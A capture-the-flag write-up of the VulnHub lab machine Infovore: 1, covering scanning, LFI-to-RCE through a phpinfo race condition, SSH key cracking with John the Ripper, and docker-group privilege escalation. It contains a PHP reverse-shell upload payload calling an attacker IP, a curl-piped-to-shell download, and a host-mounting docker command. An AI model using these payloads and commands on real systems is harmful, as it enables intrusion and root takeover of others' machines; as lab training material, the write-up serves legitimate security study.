---
description: >-
  Infovore: 1 VulnHub Linux machine writeup covering Web Enumeration, LFI (Local
  File Inclusion), Abusing file/_uploads visible in info.php (LFI2RCE via
  phpinfo() + Race Condition), System Enumeration (
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - ctf-writeup
  - vulnhub
  - vulnhub-machine
  - linux
  - infovore-1
  - web-enumeration
  - lfi-local-file-inclusion
  - system-enumeration-linpeas
  - cracking-protected-private-ssh-key
  - abusing-docker-group-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Infovore: 1 VulnHub Writeup

{% embed url="https://www.vulnhub.com/entry/infovore-1,496/" %}

{% hint style="warning" %}
Skills:

* Web Enumeration
* LFI (Local File Inclusion)
* Abusing file/\_uploads visible in info.php (LFI2RCE via phpinfo() + Race Condition)
* System Enumeration (Linpeas)
* Cracking Protected Private SSH Key
* Abusing ssh key pair trust to escape the container
* Abusing docker group (Privilege Escalation)
{% endhint %}

## Reconnaissance

#### **Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../../../../.gitbook/assets/image (1971).png" alt=""><figcaption></figcaption></figure>

#### **IP address discovery with arp-scan:**

Using the arp-scan command to detect the machine's IP address:

```bash
arp-scan -I ens33 --localnet --ignoredups
```

<figure><img src="../../../../../../.gitbook/assets/image (1976).png" alt=""><figcaption></figcaption></figure>

#### **Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 192.168.71.146 -oG allPorts
```

<figure><img src="../../../../../../.gitbook/assets/image (1972).png" alt=""><figcaption></figcaption></figure>

#### **Port Version Scan with Nmap :**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
 nmap -sCV -p80 192.168.71.146 -oN targeted
```

<figure><img src="../../../../../../.gitbook/assets/image (1973).png" alt=""><figcaption></figcaption></figure>

#### Server scan with Wappalyzer:

Using Wappalyzer to determine that the server is using Apache and PHP programming language.

<figure><img src="../../../../../../.gitbook/assets/image (1974).png" alt=""><figcaption></figcaption></figure>

#### **Identify the target version with WhatWeb**

Using WhatWeb to scan the website and identify the version of the machine (Ubuntu) and Apache:

```bash
whatweb http://192.168.71.146
```

<figure><img src="../../../../../../.gitbook/assets/image (1975).png" alt=""><figcaption></figcaption></figure>

## Reconnaissance of `info.php`

**Search for directories with Gobuster:**

Use **Gobuster** with a dictionary to find hidden access files.

```bash
gobuster dir -u http://192.168.71.146/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 20 -x php,txt,html,php.bak
```

<figure><img src="../../../../../../.gitbook/assets/image (1977).png" alt=""><figcaption></figcaption></figure>

A file named **info.php** was located, which includes the entire PHP configuration of the server.

<figure><img src="../../../../../../.gitbook/assets/image (1979).png" alt=""><figcaption></figcaption></figure>

One can observe that there is no deactivated function.

<figure><img src="../../../../../../.gitbook/assets/image (1978).png" alt=""><figcaption></figcaption></figure>

## Vulnerability File Upload:

After locating the `info.php` file, explore the possibility of uploading files to the server.

<figure><img src="../../../../../../.gitbook/assets/image (1980).png" alt=""><figcaption></figcaption></figure>

**Intercept with Burp Suite:**

Use Burp Suite to intercept the request. Change the method from "GET" to "POST".<br>

<figure><img src="../../../../../../.gitbook/assets/image (1981).png" alt=""><figcaption></figcaption></figure>

#### Request to import a text file to the server:

Use the Burp Suite request below to upload a file named `test.txt`:

```markup
Content-Type: multipart/form-data; boundary=--pwned


----pwned
Content-Disposition: form-data; name="name"; filename="test.txt"
Content-Type: text/plain

This is a Test
----pwned
```

<figure><img src="../../../../../../.gitbook/assets/image (1982).png" alt=""><figcaption></figcaption></figure>

**PHP Code Injection:**

Try to inject PHP code using the same Burp Suite structure. Change the contents of the file to be injected.

```markup
Content-Type: multipart/form-data; boundary=--pwned


----pwned
Content-Disposition: form-data; name="name"; filename="cmd.php"
Content-Type: text/plain

<?php system("bash -c 'bash -i >& /dev/tcp/192.168.71.45/443 0>&1'"); ?>
----pwned
```

#### Injection Confirmation:

Check if the injection was successful by confirming the presence of the "cmd.php" file on the server.

<figure><img src="../../../../../../.gitbook/assets/image (1983).png" alt=""><figcaption></figcaption></figure>

#### LFI search

To find a LFI vulnerability, we use the wfuz tool to identify a possible parameter redirecting to a PHP file. The command is as follows:

```bash
wfuzz -c --hl=136 -t 200 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -u "http://192.168.71.146/index.php?FUZZ=/etc/passwd"
```

<figure><img src="../../../../../../.gitbook/assets/image (1985).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../../.gitbook/assets/image (1984).png" alt=""><figcaption></figcaption></figure>

#### Difficulty with constant file change:

Unfortunately, we cannot list the contents of the cmd.php file due to the constant change of the temporary folder:

<figure><img src="../../../../../../.gitbook/assets/image (1986).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Race Condition:

Use an [automated script](https://www.insomniasec.com/downloads/publications/phpinfolfi.py) to exploit the race condition in the process.

#### Script Adaptation

We adapt the script to our particular situation.

<figure><img src="../../../../../../.gitbook/assets/image (1987).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../../.gitbook/assets/image (1989).png" alt=""><figcaption></figcaption></figure>

#### Successful access to the machine:

We manage to obtain access to the machine by exploiting the race condition.

<figure><img src="../../../../../../.gitbook/assets/image (1990).png" alt=""><figcaption></figcaption></figure>

#### Terminal Stabilization for Privilege Escalation:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Privilege Escalation:

We observe that we are in a container and use the command to find the address of the actual container (192.168.150.1). Then we check if port 22 is open on this machine.

<figure><img src="../../../../../../.gitbook/assets/image (1991).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../../.gitbook/assets/image (1997).png" alt=""><figcaption></figcaption></figure>

```bash
echo '' > /dev/tcp/192.168.150.1/22
```

<figure><img src="../../../../../../.gitbook/assets/image (1998).png" alt=""><figcaption></figcaption></figure>

### **System Enumeration (**[**LinPEAS**](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS)**):**

We use LinPEAS for the recognition of privileges:

```bash
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

<figure><img src="../../../../../../.gitbook/assets/image (1992).png" alt=""><figcaption></figcaption></figure>

#### We find an unexpected tgz folder in the root directory.

<figure><img src="../../../../../../.gitbook/assets/image (1993).png" alt=""><figcaption></figcaption></figure>

```bash
cp /.oldkeys.tgz /tmp/
cd !$
mv .oldkeys.tgz oldkeys.tgz
tar -xf oldkeys.tgz
```

### /_/_ Private Protected SSH Key Crack:/_/_

#### Identification of private SSH key

We identify a pair of OpenSSH public and private SSH keys.

<figure><img src="../../../../../../.gitbook/assets/image (1994).png" alt=""><figcaption></figcaption></figure>

#### Private key cracking:

* We observe that the private key is encrypted

<figure><img src="../../../../../../.gitbook/assets/image (1995).png" alt=""><figcaption></figcaption></figure>

* We use **ssh2john.py** to convert file content into a hash:

```bash
python2.7 /usr/share/john/ssh2john.py id_rsa
```

<figure><img src="../../../../../../.gitbook/assets/image (1996).png" alt=""><figcaption></figcaption></figure>

* Then we use John the Ripper to break the hash with a passwordlist.

```bash
john -w:/usr/share/wordlists/rockyou.txt hash
```

<figure><img src="../../../../../../.gitbook/assets/image (1999).png" alt=""><figcaption></figcaption></figure>

#### Access as root:

We get access to the machine as root.

<figure><img src="../../../../../../.gitbook/assets/image (2000).png" alt=""><figcaption></figcaption></figure>

### **Abusing SSH Key Pair Trust to Escape the Container:**

We try to migrate to another machine using the known/ hosts configuration in the container ssh directory, allowing us to connect to the admin user on the host machine.

<figure><img src="../../../../../../.gitbook/assets/image (2001).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../../.gitbook/assets/image (2002).png" alt=""><figcaption></figcaption></figure>

### **Docker Group Abuse (Privilege Escalation):**

#### [docker](../../../../../../privesc/user-groups/docker-group-linux-privilege-escalation.md) Group Membership:

We observe that we are part of the docker group.

<figure><img src="../../../../../../.gitbook/assets/image (2004).png" alt=""><figcaption></figcaption></figure>

#### Using the docker group to overcome privileges:

We exploit our membership of the docker group to mount the privileges the real machine in an admin container:

```bash
docker run -dit -v /:/mnt/root --name privesc theart42/infovore
```

<figure><img src="../../../../../../.gitbook/assets/image (2005).png" alt=""><figcaption></figcaption></figure>

PWNED :)

<figure><img src="../../../../../../.gitbook/assets/image (2006).png" alt=""><figcaption></figcaption></figure>
